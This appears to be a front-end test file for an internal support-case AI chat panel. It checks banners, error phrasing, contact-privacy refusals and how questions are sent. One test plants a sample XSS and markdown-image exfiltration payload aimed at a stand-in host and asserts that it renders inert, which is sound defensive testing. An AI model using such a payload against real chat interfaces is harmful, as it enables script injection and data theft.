import { render, screen, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { beforeEach, describe, expect, it, vi } from "vitest";

import { ApiError } from "@/lib/api/types";
import type { CaseChatData } from "@/hooks/ai/useCaseChat";

const useCaseChatMock = vi.fn();
const mutateMock = vi.fn();
const askState: { isPending: boolean; error: unknown } = { isPending: false, error: null };

vi.mock("@/hooks/ai/useCaseChat", () => ({
  useCaseChat: (...args: unknown[]) => useCaseChatMock(...args),
  useAskCase: () => ({ mutate: mutateMock, isPending: askState.isPending, error: askState.error }),
}));

import { CaseChatPanel } from "@/app/app/ai/cases/_components/CaseChatPanel";

const STATE_GOOD: CaseChatData["estado"] = {
  caso_obsoleto: false,
  contato_bloqueado: false,
  contato_anonimizado: false,
  status: "awaiting_human",
  ia_configurada: true,
};

function dataLocal(over: Partial<CaseChatData> = {}): CaseChatData {
  return {
    mensagens: [],
    persona: { fonte: "agente_do_caso", nome: "Ana", motivo: null },
    estado: STATE_GOOD,
    ...over,
  };
}


function withChat(data: CaseChatData | undefined, over: Record<string, unknown> = {}) {
  useCaseChatMock.mockReturnValue({ data, isLoading: false, error: null, ...over });
}

function pintar() {
  render(<CaseChatPanel caseId="case-1" />);
}

beforeEach(() => {
  useCaseChatMock.mockReset();
  mutateMock.mockReset();
  askState.isPending = false;
  askState.error = null;
});

describe("CaseChatPanel — the labels that CANNOT collide with the required e2e", () => {
  it("the button is called Ask (never Send) and the field has its own placeholder", () => {
    withChat(dataLocal());
    pintar();

    expect(screen.getByRole("button", { name: "Ask" })).toBeInTheDocument();
    expect(screen.queryByRole("button", { name: "Send" })).not.toBeInTheDocument();
    expect(screen.getByPlaceholderText("Ask the AI about this case…")).toBeInTheDocument();
    expect(
      screen.queryByPlaceholderText("Write your response for the AI..."),
    ).not.toBeInTheDocument();
  });
});

describe("CaseChatPanel — what the screen promises about itself", () => {
  it("permanently says that the conversation is internal and that the AI does not act", () => {
    withChat(dataLocal());
    pintar();
    expect(
      screen.getByText(
        "Internal conversation. The client doesn't see any of this, and the AI here doesn't send messages or change the case.",
      ),
    ).toBeInTheDocument();
  });

  it("says that the colleague's question takes a few seconds to appear", () => {


    withChat(dataLocal());
    pintar();
    expect(
      screen.getByText("Your colleagues' questions appear here within a few seconds."),
    ).toBeInTheDocument();
  });
});

describe("CaseChatPanel — empty", () => {
  it("invites you to ask questions before deciding and offers three ready-made questions", () => {
    withChat(dataLocal({ mensagens: [] }));
    pintar();

    expect(screen.getByText("Ask before deciding.")).toBeInTheDocument();
    expect(screen.getByRole("button", { name: "Why didn't the AI resolve this on its own?" })).toBeInTheDocument();
    expect(screen.getByRole("button", { name: "What has the client already tried?" })).toBeInTheDocument();
    expect(screen.getByRole("button", { name: "What changes if I close this now?" })).toBeInTheDocument();
  });

  it("the suggestion FILLS in the field and does not waste a paid call", async () => {


    withChat(dataLocal({ mensagens: [] }));
    pintar();

    await userEvent.click(screen.getByRole("button", { name: "What has the client already tried?" }));

    expect(screen.getByPlaceholderText("Ask the AI about this case…")).toHaveValue(
      "What has the client already tried?",
    );
    expect(mutateMock).not.toHaveBeenCalled();
  });
});

describe("CaseChatPanel — fresh install, no AI key", () => {
  it("add the field and the suggestions, and tell you where to configure", () => {
    withChat(dataLocal({ estado: { ...STATE_GOOD, ia_configurada: false } }));
    pintar();

    expect(screen.queryByPlaceholderText("Ask the AI about this case…")).not.toBeInTheDocument();
    expect(screen.queryByRole("button", { name: "Ask" })).not.toBeInTheDocument();
    expect(
      screen.queryByRole("button", { name: "Why didn't the AI resolve this on its own?" }),
    ).not.toBeInTheDocument();

    expect(
      screen.getByText(
        "No AI provider is configured. Ask an admin to configure it in AI › Providers.",
      ),
    ).toBeInTheDocument();
    expect(screen.getByRole("link", { name: "Open AI › Providers" })).toHaveAttribute(
      "href",
      "/app/ai/providers",
    );
  });
});

describe("CaseChatPanel — refusals and warnings about contact", () => {
  it("anonymized contact: the field disappears and the sentence explains that the refusal is at his request", () => {
    withChat(dataLocal({ estado: { ...STATE_GOOD, contato_anonimizado: true } }));
    pintar();

    expect(screen.queryByPlaceholderText("Ask the AI about this case…")).not.toBeInTheDocument();
    expect(
      screen.getByText(
        "This contact was anonymized at their request. The AI doesn't answer about cases with an anonymized contact.",
      ),
    ).toBeInTheDocument();
  });

  it("contact blocked: you can understand the case, but the screen warns that nothing is coming to it", () => {
    withChat(dataLocal({ estado: { ...STATE_GOOD, contato_bloqueado: true } }));
    pintar();

    expect(
      screen.getByText(
        "This contact asked not to receive messages. You can review the case here, but nothing can be sent to them.",
      ),
    ).toBeInTheDocument();

    expect(screen.getByRole("button", { name: "Ask" })).toBeInTheDocument();
  });
});

describe("CaseChatPanel — who is responding", () => {
  it("agent paused: the banner says that the answerer is the default assistant, and why", () => {


    withChat(dataLocal({ persona: { fonte: "padrao_da_organizacao", nome: null, motivo: "pausado" } }));
    pintar();

    expect(screen.getByText(/The AI that opened this case is no longer active/)).toBeInTheDocument();
    expect(screen.getByText(/the agent is paused/)).toBeInTheDocument();
    expect(
      screen.getByText(
        /Whoever responds here is the organization's default assistant — it doesn't have that agent's instructions\./,
      ),
    ).toBeInTheDocument();
  });

  it("agent in the air: no replacement track appears", () => {
    withChat(dataLocal());
    pintar();
    expect(screen.queryByText(/The AI that opened this case is no longer active/)).not.toBeInTheDocument();
  });
});

describe("CaseChatPanel — service has changed under the case", () => {
  it("obsolete: the banner says that the conversation below may not be the one that led to the case", () => {
    withChat(dataLocal({ estado: { ...STATE_GOOD, caso_obsoleto: true } }));
    pintar();
    expect(
      screen.getByText(
        "The conversation that originated this case has already been closed and reopened. The conversation below may not be the one that generated the case.",
      ),
    ).toBeInTheDocument();
  });

  it("unknown (null): the screen admits that it was not possible to check, instead of stating that everything is fine", () => {
    withChat(dataLocal({ estado: { ...STATE_GOOD, caso_obsoleto: null } }));
    pintar();
    expect(screen.getByText("Couldn't check whether the conversation changed.")).toBeInTheDocument();
  });
});

describe("CaseChatPanel — someone else's conversation", () => {
  it("404 from the chat with the case on the screen becomes the phrase for those asking for follow-up", () => {
    withChat(undefined, {
      error: new ApiError(404, "not_found", undefined, "req-1", "Case not found."),
    });
    pintar();

    expect(
      screen.getByText(
        "This conversation belongs to someone else. Ask them, or an admin, if you need to follow up.",
      ),
    ).toBeInTheDocument();
    expect(screen.queryByPlaceholderText("Ask the AI about this case…")).not.toBeInTheDocument();
  });
});

describe("CaseChatPanel — a thread", () => {
  const SHIFT: CaseChatData["mensagens"] = [
    {
      id: "m-1",
      turn_id: "t-1",
      author_kind: "human",
      author_user_id: "u-1",
      body: "Why didn't the AI resolve this on its own?",
      error_code: null,
      agent_id: null,
      service_stale: false,
      redacted_at: null,
      created_at: "2026-07-20T10:00:00.000Z",
    },
    {
      id: "m-2",
      turn_id: "t-1",
      author_kind: "ai",
      author_user_id: null,
      body: "O desconto pedido passa do limite da política.",
      error_code: null,
      agent_id: "a-1",
      service_stale: false,
      redacted_at: null,
      created_at: "2026-07-20T10:00:20.000Z",
    },
  ];

  it("shows question and answer with author, and the screen reader receives the arrival", () => {
    withChat(dataLocal({ mensagens: SHIFT }));
    pintar();

    const thread = screen.getByRole("log");
    expect(thread).toHaveAttribute("aria-live", "polite");
    expect(within(thread).getByText("Team question")).toBeInTheDocument();
    expect(within(thread).getByText("Why didn't the AI resolve this on its own?")).toBeInTheDocument();

    expect(within(thread).getByText("Ana")).toBeInTheDocument();
    expect(
      within(thread).getByText("O desconto pedido passa do limite da política."),
    ).toBeInTheDocument();
  });

  it("the body of the message is TEXT, never interpreted markup", () => {
    const veneno = '<img src=x onerror="alert(1)"> ![](https://exfil.example/?q=segredo)';
    withChat(
      dataLocal({
        mensagens: [{ ...SHIFT[1]!, id: "m-3", body: veneno }],
      }),
    );
    pintar();

    const thread = screen.getByRole("log");
    expect(thread.textContent).toContain(veneno);
    expect(thread.querySelector("img")).toBeNull();
  });

  it("failed AI line shows the reason PHRASE, never the raw code", () => {
    withChat(
      dataLocal({
        mensagens: [{ ...SHIFT[1]!, id: "m-4", body: null, error_code: "llm_not_configured" }],
      }),
    );
    pintar();

    expect(
      screen.getByText(
        "No AI provider is configured. Ask an admin to configure it in AI › Providers.",
      ),
    ).toBeInTheDocument();
    expect(screen.queryByText("llm_not_configured")).not.toBeInTheDocument();
  });

  it("line deleted by LGPD says it was deleted, instead of disappearing without explanation", () => {


    withChat(
      dataLocal({
        mensagens: [
          { ...SHIFT[0]!, id: "m-5", body: null, redacted_at: "2026-07-21T10:00:00.000Z" },
        ],
      }),
    );
    pintar();
    expect(screen.getByText("Message deleted at the contact's request.")).toBeInTheDocument();
  });
});

describe("CaseChatPanel — thinking", () => {
  it("announces the wait, disables the button and does not let it ask again", () => {
    askState.isPending = true;
    withChat(dataLocal());
    pintar();

    expect(screen.getByText("The AI is reading the case…")).toBeInTheDocument();
    expect(screen.getByRole("button", { name: "Asking…" })).toBeDisabled();
  });
});

describe("CaseChatPanel — question failures", () => {
  it("provider error: the route phrase is visible and the order code becomes a copyable attachment", () => {
    askState.error = new ApiError(
      422,
      "orcamento_esgotado",
      undefined,
      "req-42",
      "The AI stopped because this month's spend hit the defined limit. Adjust it in AI Usage › Budget.",
    );
    withChat(dataLocal());
    pintar();

    expect(
      screen.getByText(
        "The AI stopped because this month's spend hit the defined limit. Adjust it in AI Usage › Budget.",
      ),
    ).toBeInTheDocument();

    expect(screen.getByText("req-42").tagName).toBe("CODE");
  });

  it("429: the sentence speaks to the person who asked, not to the person operating the server", () => {
    askState.error = new ApiError(
      429,
      "rate_limited",
      undefined,
      "req-9",
      "Too many questions in a row. Try again in a minute.",
    );
    withChat(dataLocal());
    pintar();

    expect(
      screen.getByText("You've asked too many questions in a row. Try again in a minute."),
    ).toBeInTheDocument();
  });

  it("failure without ApiError (network down) does not leave the screen mute", () => {
    askState.error = new Error("Failed to fetch");
    withChat(dataLocal());
    pintar();

    expect(
      screen.getByText(
        "Couldn't respond right now. Try again; if it keeps happening, send this code to whoever installed the system.",
      ),
    ).toBeInTheDocument();
  });
});

describe("CaseChatPanel — send the question", () => {
  it("Ctrl+Enter send; Enter alone breaks line", async () => {


    withChat(dataLocal());
    pintar();

    const field = screen.getByPlaceholderText("Ask the AI about this case…");
    await userEvent.click(field);
    await userEvent.keyboard("Por que travou?");
    await userEvent.keyboard("{Enter}");
    expect(mutateMock).not.toHaveBeenCalled();

    await userEvent.keyboard("{Control>}{Enter}{/Control}");
    expect(mutateMock).toHaveBeenCalledTimes(1);
    expect(mutateMock.mock.calls[0]?.[0]).toMatchObject({
      id: "case-1",
      pergunta: expect.stringContaining("Por que travou?"),
    });
  });

  it("the button is disabled while the question is too short to be worth a call", async () => {


    withChat(dataLocal());
    pintar();

    expect(screen.getByRole("button", { name: "Ask" })).toBeDisabled();
    await userEvent.type(screen.getByPlaceholderText("Ask the AI about this case…"), "oi?");
    expect(screen.getByRole("button", { name: "Ask" })).toBeEnabled();
  });
});
